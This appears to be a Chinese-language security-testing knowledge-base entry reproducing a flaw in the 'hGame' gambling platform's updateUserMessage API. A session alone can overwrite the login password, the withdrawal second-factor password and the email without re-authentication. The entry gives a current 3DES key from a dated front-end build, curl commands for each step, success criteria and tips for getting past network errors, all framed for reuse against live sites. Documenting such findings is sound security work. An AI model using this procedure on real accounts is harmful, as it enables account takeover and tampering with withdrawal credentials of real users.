# hGame /api/userLogin/updateUserMessage 凭据字段免再认证覆盖（password / payouts_pwd / email）

## 适用场景 / 这条能干什么

hGame 系多租户博彩站群（`gameTableId` 租户路由；前端 S3 静态托管、API 独立域；
`/api/userLogin/*` 统一 3DES-ECB `params` 信封）。

`POST /api/userLogin/updateUserMessage` 对三类**凭据字段**只校验「有一个有效登录会话」，
不要求旧口令、短信 / 邮箱验证码、`deviceId` 或任何二次确认：

- `payouts_pwd`（提现第二因子）——首设与二次覆盖都直接落库，`isSetPayoutPwd` F→T；
- `password`（登录口令）——改写后用新口令真实登录成功（账号接管）；
- `email`（邮箱绑定）——无验证邮件即绑定，可再传空串清空。

> 与同端点 phone 分支（改绑手机号绕过短信 OTP）的差异见文末「与已有条目的关系」。

## 前置条件

1. 一个有效 hGame 登录会话：`Authorization: <token>`（登录返回）或 `Cookie: JSESSIONID=<token>`。
2. 3DES-ECB 客户端：`KEY` 必须从**当次前端 bundle 现取**
   （枚举 S3 上 JS，grep `Des` / `3DES` / `encrypt(`）。
   本实例 2026-11-10 构建为 `6E0CCC3CF809F78350504D4C`；换构建后抄历史值必失败。
   信封固定：`{"params":"<base64(3DES-ECB(JSON))>"}`，PKCS5/7 padding。
3. 直连：`curl -sk --noproxy '*' --http1.1`，串行 pacing 4~5s
   （边缘偶发 TLS UNEXPECTED_EOF）。
4. **只操自建账号**；口令改动后立刻改回，避免锁死。

## 步骤 0：基线

```bash
# 登录（password = 32 位大写 MD5(明文口令)；字段名是 langue，不是 language）
curl -sk --noproxy '*' --http1.1 -X POST "https://<API_HOST>/api/userLogin/login" \
  -H 'Content-Type: application/json' \
  -d '{"params":"<base64(3DES({gameTableId:250,domainUrl:"<域>",langue:"en_US",username:"<自建账号>",password:"<MD5(原口令)>"}))>"}'
# 期望 200 {"verify":{"sign":"success","desc":"Login successful"},"data":"<3DES密文>"}
# 解密 data → {"token":"<token>","userVo":{"id":<uid>,...}}

# 第二因子基线
curl -sk --noproxy '*' --http1.1 -X POST "https://<API_HOST>/api/userLogin/findUserStatus" \
  -H 'Content-Type: application/json' -H 'Authorization: <token>' \
  -d '{"params":"<base64(3DES({gameTableId:250,domainUrl:"<域>",langue:"en_US"}))>"}'
# 期望 data.isSetPayoutPwd = "F"（未设置）
```

同时记录只读账务基线（`/api/open/userAccount/findByUserId`、
`<apinet>/apinet/api/balanceLedger/getMyDetail`），用于事后证明零账务变化。

## 步骤 1：首设提现第二因子（核心）

请求体解密后**只有** `gameTableId` / `langue` / `payouts_pwd`
（无 `oldPwd`、无 `smsCode`、无 `deviceId`、无 `captcha`）：

```bash
curl -sk --noproxy '*' --http1.1 -D - -X POST "https://<API_HOST>/api/userLogin/updateUserMessage" \
  -H 'Content-Type: application/json' -H 'Authorization: <token>' \
  -d '{"params":"<base64(3DES({gameTableId:250,langue:"en_US",payouts_pwd:"<MD5(\"000000\") 大写>"}))>"}'
# 期望 200 / ~71B {"verify":{"sign":"success","desc":"Operation successful"},"data":null}
```

回读 `findUserStatus` → `isSetPayoutPwd` 由 `F` 翻 `T` = 真实落库，不是空成功桩。

## 步骤 2：已设置后再次覆盖（排除「仅首次」）

用不同新值再发同一请求 → 200 success，回读仍 `T`。
说明该字段每次可任意覆盖、永不校验旧值。

## 步骤 3：改登录口令并用新口令登录（账号接管判据）

```bash
# 改口令
... updateUserMessage
{"params":"<base64(3DES({gameTableId:250,domainUrl:"<域>",langue:"en_US",password:"<MD5(新口令)>"}))>"}
# 期望 200 success

# 用新口令登录 = 真实变更
... POST /api/userLogin/login {..., "password":"<MD5(新口令)>"}
# 期望 200 {"verify":{"sign":"success","desc":"Login successful"}} + 新 token

# 立即改回原口令并复登，确认未锁死
```

判据：新口令登录成功 → 口令真实落库（不是前端假成功）；
改回后原口令可登录 → 闭环、无残留。

## 步骤 4：email 分支同族

```bash
... updateUserMessage {"params":"<base64(3DES({...,"email":"attacker_probe@example.com"}))>"}
# 200 success；回读 findUserStatus → isSetEmail 由 F 翻 T（无验证邮件、无 token 确认）
... updateUserMessage {"params":"<base64(3DES({...,"email":""}))>"}
# 200 success；isSetEmail 回 F（可逆、无残留）
```

## 判据汇总

| 检查 | 阳性信号 |
|---|---|
| 提现因子首设 | 200 success + `isSetPayoutPwd` F→T |
| 二次覆盖 | 200 success + 仍 T（换值也受理） |
| 改登录口令 | 200 success + **新口令登录成功** + 旧口令失效 |
| email | 200 success + `isSetEmail` F→T，可为空清空 |
| 鉴权边界 | 无 token / 伪造 token → `sessionTimeOut`「No access permission, please log in first」 |

## 边界（如实，别夸大）

- 有会话鉴权门：无 token 不可写；服务端按会话取用户，夹带 `userId` 不改他人（非 IDOR）。
- **提现侧采信度未完成判定**：带新设 `payouts_pwd` 与故意错误值打
  `POST /open/trans/payouts` 均返回同一 `20176 "Guest withdrawal is not supported,
  please complete activation first"` —— 激活门先于密码校验，
  本轮**无法证明**该字段进入提现鉴权分支。这是未完成判据，不是证伪。
- 45 发全程零账务变化：`balance=0.00 / bet_balance=70.00 / withdrawable=0.00`，
  `breakdown.deposit=0.00`，流水 `total=2` 不变。
- 影响是「凭据轮换免再认证」：持有有效会话者（token 泄露 / 共用设备 / 输出编码问题）
  可一步改登录口令接管账号、覆盖提现第二因子。要拿到钱还需通过激活 / 出款门，未验证。

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 502 / TLS EOF / 大 HTML | 走了代理；必须 `--noproxy '*' --http1.1`，串行 ≥4s |
| 登录失败 / 参数解析错 | 3DES KEY 过期（必须现取）；password 要 32 位大写 MD5；字段是 `langue` |
| `sessionTimeOut` | Authorization 没带 / token 过期；重登换 token |
| 改成 success 但旧口令仍可用 | 可能只写了空操作桩；必须用新口令登录验证 |
| 想改别人 | 服务端按会话取用户，无 IDOR；夹带 userId 无效 |
| 提现侧打不通 | 20176 激活门在前；先完成激活，不要误判为密码校验存在 |

## 与已有条目的关系

同端点 phone 分支（改绑手机号绕过短信 OTP）已有独立条目
`hgame-userlogin-updateusermessage-phone-otp-bypass`（kb id 27251）。
本条覆盖 **password / payouts_pwd / email** 三个凭据字段，影响是账号接管与提现因子覆盖；
两条互补，复用 / 复现时按字段分支各取所需，不要互相覆盖。